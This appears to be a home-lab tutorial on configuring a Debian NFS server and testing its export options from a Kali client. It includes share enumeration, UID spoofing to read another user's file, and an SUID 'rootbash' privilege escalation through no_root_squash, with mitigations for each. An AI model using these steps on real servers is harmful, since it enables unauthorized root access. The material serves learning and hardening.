> [!NOTE]
> Configure an NFS server using the Debian operating system, allowing the client to upload files to and download files from the server.

## 🛠️ Requirements and Recommendations
- Debian operating system
- Client machine (in this case, it is Kali Linux, though it could be any Linux distribution)

## NFS Server Configuration
For this scenario, the server package will be installed, and key settings—such as `nohide`, `no_root_squash`, and `all_squash`—will be implemented within the configuration file within an environment. Additionally, UIDs will be synchronized:
### Step 1: Installation of server packages
1. First, the NFS server is installed; to do this, the package manager (`apt`) is updated, and then the necessary package is imported.
``` bash
sudo apt update && sudo apt install -y nfs-kernel-server
```
--- 
With this, the server is now prepared, and you can proceed to create the directories that will serve as shares for the client.
2. Now, the test structure is created on the server:
``` bash
#  Base folder for general tests
sudo mkdir -p /srv/nfs/general 
sudo mkdir -p /srv/nfs/general/secret_nest

# Folder for testing privilege escalation (no_root_squash) 
sudo mkdir -p /srv/nfs/dev_share 

# Folder for testing forced isolation (all_squash) 
sudo mkdir -p /srv/nfs/public_upload 

# Generate test files
echo "General root access" | sudo tee /srv/nfs/general/readme.txt 
echo "Nested confidential data" | sudo tee /srv/nfs/general/secret_nest/secret.txt
```
Several folders have been created in this section; the reason for this is:
- **General tests**: the goal is to understand the basic concepts; additionally, there is a parameter called `nohide` that allows for the visibility of subdirectories within a shared repository—which is why "secret_nest" is created.
- **Privilege escalation:** Obtaining root privileges by spoofing the UID/GID from the client
- Then, files are created to test the established parameters.
---
3. Next, we will mount a temporary file system (tmpfs) to test the `nohide` parameter:
``` bash
sudo mount -t tmpfs tmpfs /srv/nfs/general/secret_nest 
echo "This is on a filesystem mounted underneath." | sudo tee /srv/nfs/general/secret_nest/separate_disk.txt
```
`nohide` applies to disk partitions, not to the directories themselves; for instance, if I have two directories on `/dev/sda1`, this counts as a single volume, and NFS will never hide it—even with `nohide` disabled. That is the reason for this partition.  

![Image in Spanish](/assets/nohide.png)  

Something interesting happens here: before mounting this temporary file system, the folder already contained a file (`secret.txt`), but due to the mounting process, that file becomes temporarily inaccessible.
For this reason, a new file is created on this `tmpfs` to allow for testing.

---
4. Now for the interesting part: this is where the shares and their respective parameters are configured—including setting them to be public—by editing the `/etc/exports` file.
``` text
# Case 1: Default behavior (implicit hide)
# When mounting /srv/nfs/general, 'secret_nest' will appear empty.
/srv/nfs/general               *(ro,sync,no_subtree_check)

# Case 2: Expose the child filesystem with `nohide`
/srv/nfs/general/secret_nest *(ro,sync,nohide,no_subtree_check)

# Case 3: Classic PrivEsc vector (no_root_squash)
# Allows the client's root user to write as root on the server
/srv/nfs/dev_share              *(rw,sync,no_subtree_check,no_root_squash)

# Case 4: Identity forcing (all_squash)
# Squash any user to nobody/nogroup (anonuid/anongid)
/srv/nfs/public_upload          *(rw,sync,no_subtree_check,all_squash,anonuid=1001,anongid=1001)
```
Several parameters are already a bit explicit like `ro` (read only) or `rw` (read write), but there are also `sync`, `no_subtree_check`, and the squash types: `root_squash`, `no_root_squash` and `all_squash`

<details> 
<summary>📖 Here are more specific details on the configuration of each parameter.</summary> 

- The `sync` option forces the server to write data to the hard disk before responding to the client to confirm the operation; this ensures persistence and security, though it is slower. Conversely, `async` writes data to RAM, notifies the user that the operation is complete, and subsequently writes the data to the disk. This is less secure, as a server failure could result in the loss of that data.
- The `subtree_check` option acts as a root-path verifier; it uses the inode to confirm that a file remains within its intended path and has not been moved. An issue arises if another user moves a file you are accessing, as the verification process will then fail. Using `no_subtree_check` disables this verification, thereby avoiding such errors; however, it introduces a risk: if an attacker discovers the inode of a file, they could potentially access it even if it is not explicitly shared.
Next, there are the `squash` options, which are designed to restrict a client's privileges on the server:
- `root_squash`: If the `root` user attempts to read or write a resource on the server, their privileges are "squashed" (mapped) to an unprivileged user (typically `nobody`/`nogroup`).
- `no_root_squash`: With this parameter, the client's `root` user retains `root` privileges on the server (UID 0), which could allow an attacker to escalate their privileges.
- `all_squash`: The most restrictive option; all users—regardless of their original identity—are mapped to the `nobody` user.

</details>

---
5. The server does not apply the configuration simply by saving the information; you must also instruct it to refresh.
``` bash
sudo exportfs -rav
```

<details> 
<summary>📖 Why -rav?</summary> 

- `exportfs` acts as a bridge between the configuration file (`/etc/exports`) and the kernel table used to serve files over the network.
- `r` stands for "Re-export"; it re-exports the directories listed in the file and removes any that have been deleted or commented out from the active table.
- `a` stands for "All"; this applies the operation to all configured directories rather than a specific path.
- `v` stands for "Verbose"—a classic option—which displays any errors that may have occurred, as well as which directories are being exported or unexported, in the console.

</details>

---

6. Restart the service
``` bash
sudo systemctl restart nfs-kernel-server
```
In production environments, this is not typically done; however, since this is a lab setting, the daemons are also restarted to ensure that changes have taken effect, especially when significant modifications are made in a short period of time.

---
### Step 2: Testing from the client side
On the client’s or attacker’s machine, that server is used as an attack vector to potentially escalate privileges or, at the very least, to enumerate services or sensitive information.
1. Install the basic NFS service client on the client:
``` bash
sudo apt install -y nfs-common
```
From this point on, the process is divided into 5 phases—bearing in mind that 4 test cases had previously been configured in the `/etc/exports` file and the first one is used to test user imports—meaning that no phase is dependent on the one before it.

---
#### Phase 1: Enumeration of exposed resources
This phase is used to display available exports and NFS services.
1. See which shares are available for mounting.
``` bash
showmount -e <IP_NFS_SERVER>
```
An `*` appears next to the available shares. Do you recall the configuration settings in `/etc/exports`? This symbol appeared before the parameters; it represents ACLs (Access Control Lists) and indicates that anyone can mount those shares. If something like `*.corp.local` is specified, then only clients within that domain have access.

---

2. Inspect RPC services and active ports
``` bash
rpcinfo -p <IP_NFS_SERVER>
```
It is used to see on which ports the various NFS services are mounted.

---
#### Phase 2: Verifying what `nohide` does
1. I would love to be able to say that you can simply remove the `nohide` parameter on the server and be done with it—but that’s not the case. Instead, I will outline a few simple steps to resolve this issue while keeping `nohide` in place (though the logic behind all of this was quite a headache).

<details> 
<summary>📖 What exactly happened? </summary> 

At the start of the lab, a file named `secret.txt` was created on the physical disk, and then a `tmpfs` was mounted over it; this introduces a somewhat complex factor:
- The server performs lookups without regard for the root directory (`no_subtree_check`, as explained in step 1.4); consequently, it previously pointed to `secret.txt`—a reference that persists (via its inode). Therefore, simply removing `nohide` will not hide the file; it will remain visible instead of appearing empty.
Likewise, in order for the `separate_disk.txt` file to appear, the directory where the `tmpfs` is mounted must be emptied to prevent such issues from occurring.

</details>

---

2. First, the tmpfs is temporarily unmounted in order to delete the file located on the physical disk.
``` bash
sudo umount /srv/nfs/general/secret_nest
```

---

3. Once unmounted, the file on the physical disk can be deleted, as it is no longer inaccessible.
``` bash
rm -rf /srv/nfs/general/secret_nest/*
```

---

4. Once the file has been deleted from the disk, the `tmpfs` can be remounted, as the directory is now empty and `no_subtree_check` no longer points to any inode.
``` bash
mount -t tmpfs tmpfs /srv/nfs/general/secret_nest
```

---

5. Next, a file is created in the tmpfs; this will serve to verify that the file system mount has been performed correctly.
``` bash
echo "THIS IS ON TMPFS" | sudo tee /srv/nfs/general/secret_nest/separate_disk.txt
```
You can quickly verify here that this is the only file that has been created by listing the files in the directory: `ls -la /srv/nfs/general/secret_nest`

---

6. Now for the interesting part: you need to switch to `subtree_check` in the `general/` directory (I know I mentioned that this could cause synchronization errors, but there’s an explanation for that later on). This is done in `/etc/exports`.
``` bash
/srv/nfs/general  *(ro,sync,subtree_check)
```
This is because, since we are mounting the `tmpfs`, the server must verify that this is indeed the newly mounted file system; otherwise, it would point back to the old one (the physical disk).

---

7. The cache is cleared and the service is restarted to ensure that the changes have been applied.
``` bash
sudo exportfs -ua 
sudo exportfs -rav
```

---

8. **On the client side**, a folder is created to mount the share.
``` bash
mkdir -p /mnt/general_test
```
`/mnt` is used for temporarily mounting file systems or storage devices; this is one such case.

---

9.  Next, the share is mounted within that directory.
``` bash
sudo mount -t nfs <IP_NFS_SERVER>:/srv/nfs/general /mnt/general_test
```
This describes the server directory where the share is located, as well as the client directory where the mount will be performed.
You can even revert to `no_subtree_check`, if desired, to avoid errors.

---

10. Now it is checked whether `nohide` is active, since the configuration file was set up to make this folder exposed—and indeed it is.

![Image in Spanish](/assets/separated_disk.png)

---

11. Then it’s just a matter of deleting `nohide` from the configuration file. 
``` text
/srv/nfs/general/secret_nest *(ro,sync,no_subtree_check)
```
And in this way, the files in the hidden directory are no longer exposed, because, as we know, the `secret_nest` directory is a separate partition and, consequently, is not shared.  

![Image in Spanish](/assets/hide.png)

---
#### Phase 3: UID spoofing tests (AUTH_SYS)
In this part, the objective is to gain access to the server by impersonating a user via their UID.
1. **On the server side**, a user is created with an arbitrary name and an arbitrary UID.
``` bash
sudo useradd -u 1050 auditor
```

---

2. Then, a file is created so that, once opened by the attacker, the impersonation is confirmed.
``` bash
echo "Confidential audit report" | sudo tee /srv/nfs/dev_share/audit.txt
```

---

3. The newly created user is added as the owner of the file, ensuring that their UID is associated with the ownership.
``` bash
sudo chown auditor:auditor /srv/nfs/dev_share/audit.txt
```

---

4. Finally, write (2) and read (4) permissions are granted only to the file owner (auditor, 2+4=6 -> 600)
``` bash
sudo chmod 600 /srv/nfs/dev_share/audit.txt
```

---

5. **On the client side**, it is advisable to create another directory to avoid overlapping mounts.
``` bash
sudo mkdir -p /mnt/dev_share
```

---

6. Now that setup is being imported.
``` bash
sudo mount -t nfs -o nolock,vers=3 <IP_SERVER_NFS>:/srv/nfs/dev_share /mnt/dev_share
```
If you check the file in the mount now, it shows "permission denied" because we are not the user who owns it.

![Image in Spanish](/assets/denying_permissions.png)

---

7. A user is created that will take the place of the file owner on the server, and we switch to that user.
``` bash
sudo useradd -u 1050 attacker
sudo su attacker
```

---

8. It is now verified that the file can be accessed without the need for any password.
``` bash
cat /mnt/dev_share/audit.txt
```
And this is how the desired content is presented  

![Image in Spanish](/assets/Getting_confidential_access.png)

---
#### Phase 4: Privilege Escalation Testing (`no_root_squash`)
This stage involves a significant privilege escalation; if successful, it can grant root access on the server. This leverages the `dev_share` directory—which was mounted in the previous step and corresponds to "Case 3" in the configuration file.
It should be noted that this scenario assumes the administrator executes the binary on the NFS server—an unrealistic premise. In a real-world attack, the adversary would first need to gain access to a user account (e.g., via SSH or another vector); even a low-privileged user account is sufficient.
1. **On the client side**, we return to the root user and, using one of the binaries in Kali that provides us with a bash shell, we will save one of those users.
``` bash
sudo cp /bin/bash /mnt/dev_share/rootbash
```

---

2. Then the SUID bit is assigned to it, through which it will have root privileges.
``` bash
sudo chmod +s /mnt/dev_share/rootbash
```

---

3. Finally, permissions are assigned so that all users can write to, read, and execute the file (777).
``` bash
sudo chmod 777 /mnt/dev_share/rootbash
```

---

4. **On the server side**, it is executed from an unprivileged session; in this way, the attacker obtains a shell with root privileges.
``` bash
/srv/nfs/dev_share/rootbash -p
```
It should be noted that the resulting terminal is not interactive—it is basic—but it does demonstrate the escalation.

![rootbash File](/assets/rootbash.png)

**Mitigation:** This can be resolved using `root_squash`—which is typically enabled by default—as it prevents root users from operating as such, forcing them to act as the "nobody" user instead.

---

#### Phase 5: Definitive mitigation of escalation via `no_root_squash`
While `root_squash` mitigates the root user by mapping it to an unprivileged "nobody" user, other users can still be impersonated using the UID technique discussed earlier. To address this, `all_squash` can be used, which maps all users to a "nobody" user. In this instance, the final `public_upload` directory is used.
1. **On the server side**, to verify that the person uploading files is using a "nobody" user account, you must configure the share permissions to allow anyone to perform such uploads (normally, a "nobody" user wouldn't even have permission to do this, which is why it is more secure).
``` bash
sudo chmod 777 /srv/nfs/public_upload
```

---

2. Then the service is refreshed.
``` bash
sudo exportfs -rav
```

---

3. **On the client side**, the folder where the share from the server will be mounted is created.
``` bash
sudo mkdir -p /mnt/public_upload
```

---

4. Then, the share is mounted in that folder.
``` bash
sudo mount -t nfs -o nolock <IP_NFS_SERVER>:/srv/nfs/public_upload /mnt/public_upload
```

---

5. Likewise, on the client side, to verify this user squashing, two files will be created using different users. The first one will be created as root.
``` bash
sudo touch /mnt/public_upload/root_file.txt
```

---

6. And the other one with any other user
``` bash
touch /mnt/public_upload/kali_file.txt
```
When performing a check from the client, UID 1001 is displayed—the value configured in `/etc/exports` for "nobody" (which has UID 65534 in Linux)—regardless of who created the item.

![Root File](/assets/root_file.png)

In the case of the server, the result is obviously the same, as it involves a mount of the share.
![Server Root](/assets/server_root.png)

---
## Key Takeaways 
- While installing packages, I used the AND (&&) operator. It’s surprising that, until now, I didn’t understand how it works—I had assumed the conditions were evaluated simultaneously. In reality, they are evaluated from left to right; if the preceding command fails, the subsequent one is not executed. That’s why I encountered an error: the package installation failed, yet the package manager itself was still updated. In contrast, with the OR (||) operator, the first command can fail, but the next command will still be executed.

## Resources
- We were discussing `chmod 700` and `chmod 777`, which grant permissions to the file owner and to users in general; there’s a great calculator that explains what these numbers mean in terms of the permissions you want to set.: [chmod calculator](https://chmodcommand.com/chmod-700/)

